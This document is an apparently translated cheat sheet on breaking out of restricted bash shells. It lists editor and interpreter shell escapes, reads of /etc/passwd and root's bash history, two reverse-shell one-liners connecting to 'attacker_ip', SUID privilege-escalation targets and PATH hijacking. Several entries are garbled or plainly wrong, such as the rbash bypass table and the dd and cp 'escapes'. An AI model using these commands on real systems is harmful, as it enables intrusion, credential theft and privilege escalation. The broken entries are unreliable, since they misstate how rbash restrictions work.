# Comprehensive Guide to Escaping from Bash Jail

## Escape Decision Tree

```
Constrainedshell (rbash/rksh)
├── Can `cd` be used?
│ ├── `Can` → `cd /; sh` switches to the full shell
│ └── Cannot → Find the editor/other command
├── Can quotation marks/escape characters be used?
│   ├── Can → `whoami` or `$ (whoami)`
│ └── Cannot → Find another way to execute the command
├── Can you access special files?
│ ├── /dev/tcp → reverse shell
│ ├── /proc → reading sensitive files
│ └── Can read HISTFILE → Read history commands
└── Is there a command whitelist?
    ├── vi/vim →:! /bin/sh escape sequence
    ├── awk → awk 'BEGIN {system("id")}'
    ├── find → find ... -exec
    └── python/perl → Execute the command directly
```

## Escape Techniques

### 1. Editor Escape
```bash
vi/vim::!/bin/sh or:!/bin/bash
vim:   :shell
less:  !/bin/sh
more:  !/bin/sh
man:   !/bin/sh
```

### 2. Programming Language Escape Mechanisms
```bash
awk:    awk 'BEGIN {system("whoami")}'
perl:   perl -e 'system("whoami")'
python: python -c 'import os; os.system("whoami")'
ruby:   ruby -e 'system("whoami")'
lua:    lua -e 'os.execute("whoami")'
```

### 3. File-operation escape
```bash
find:   find / -exec whoami \;
dd:     dd if=/dev/null of=/dev/null
cp:     cp /dev/null /tmp/a; cat /tmp/a
```

### 4. Special File Descriptors
```bash
# Reading /etc/passwd
cat /etc/passwd
dd if=/etc/passwd
```

### 5. Read historical commands
```bash
cat ~/.bash_history
cat /root/.bash_history
```

### 6. Reverse Shell
```bash
bash -i >& /dev/tcp/attacker_ip/port 0>&1
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker_ip",port));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```

## rbash Special Restrictions

| Restrictions | Bypass Methods |
|------|---------|
| Cannot CD | `cd /; /bin/bash` |
| Cannot be used / | Use relative paths or built-in commands |
| The $ syntax cannot be used | Backticks `` `$var` `` |
| Environment variables cannot be used | Inherits the environment variables of the parent process|
| Cannot redirect | `/dev/null` Writing file |

## Elevating Privileges Using SUID

```bash
# Search for SUID files
find / -perm -4000 2>/dev/null

# Common SUID privilege escalation vulnerabilities
/usr/bin/sudo
/usr/bin/python
/usr/bin/perl
/bin/more
/bin/less
/bin/awk
/bin/nice
```

## Using the PATH Variable

```bash
# If the PATH can be set
export PATH=/tmp:$PATH
# Place the malicious program in /tmp.
```
